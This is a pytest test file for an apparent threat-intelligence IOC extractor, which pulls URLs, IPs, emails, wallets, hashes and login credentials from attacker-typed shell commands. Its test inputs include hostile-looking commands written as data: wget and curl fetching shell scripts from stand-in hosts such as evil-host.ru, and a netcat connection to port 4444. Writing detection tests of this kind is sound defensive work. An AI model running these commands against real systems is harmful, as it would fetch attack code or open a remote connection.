"""IOC extraction from what attackers type, with no network: the warninglists are pinned empty."""
import pytest

from threat_intel import ioc_extractor as ie


@pytest.fixture(autouse=True)
def offline_lists(monkeypatch):
    # load_fp_lists() downloads MISP warninglists; a test must not depend on the network
    monkeypatch.setitem(ie._fp_state, "loaded", True)
    monkeypatch.setitem(ie._fp_state, "sets", {})
    monkeypatch.setitem(ie._fp_state, "tlds", set(ie._TLD_FALLBACK))
    ie._extract_cached.cache_clear()


def found(text):
    return set(ie.extract_from_text(text))


@pytest.mark.parametrize("text, ioc", [
    ("wget http://198.51.100.7/x.sh", ("url", "http://198.51.100.7/x.sh")),
    ("curl hxxp://evil-host[.]ru/a.sh", ("url", "http://evil-host.ru/a.sh")),   # defanged
    ("nc 45.33.32.156 4444", ("ipv4", "45.33.32.156")),
    ("mail bad@evil-host.ru", ("email", "bad@evil-host.ru")),
    ("echo 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", ("wallet_btc", "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa")),
    ("sha256sum 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
     ("sha256", "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08")),
])
def test_extracts(text, ioc):
    assert ioc in found(text)


@pytest.mark.parametrize("text", [
    "ssh root@10.0.0.5",                 # private address
    "scp x root@203.0.113.9:/tmp",       # documentation range (TEST-NET-3)
    "ls -la /tmp",
])
def test_nothing_to_report(text):
    assert not {i for i in found(text) if i[0] == "ipv4"}


def test_store_merges_one_ioc_seen_in_two_sessions():
    rows = [{"session_id": sid, "cmd": "wget http://198.51.100.7/x.sh", "src_ip": "45.33.32.20",
             "timestamp": ts, "fi_score": fi}
            for sid, ts, fi in (("a", "2026-06-01 12:00:00", 3), ("b", "2026-06-02 08:00:00", 1))]
    recs = {(r["type"], r["value"]): r for r in ie.build_iocs(rows).records()}
    url = recs[("url", "http://198.51.100.7/x.sh")]
    assert (url["count"], url["sessions"], url["max_fi"]) == (2, ["a", "b"], 3)
    assert (url["first_seen"], url["last_seen"]) == ("2026-06-01 12:00:00", "2026-06-02 08:00:00")
    assert "T1105" in url["techniques"]
    assert ("ipv4", "45.33.32.20") in recs          # the attacker's own source address


def test_login_attempts_become_credentials():
    store = ie.build_iocs([], [{"username": "root", "password": "admin123", "src_ip": "10.0.0.9",
                                "timestamp": "2026-06-01 12:00:00"}])
    types = {(r["type"], r["value"]) for r in store.records()}
    assert types == {("credential", "root:admin123")}    # a private source is not an IOC
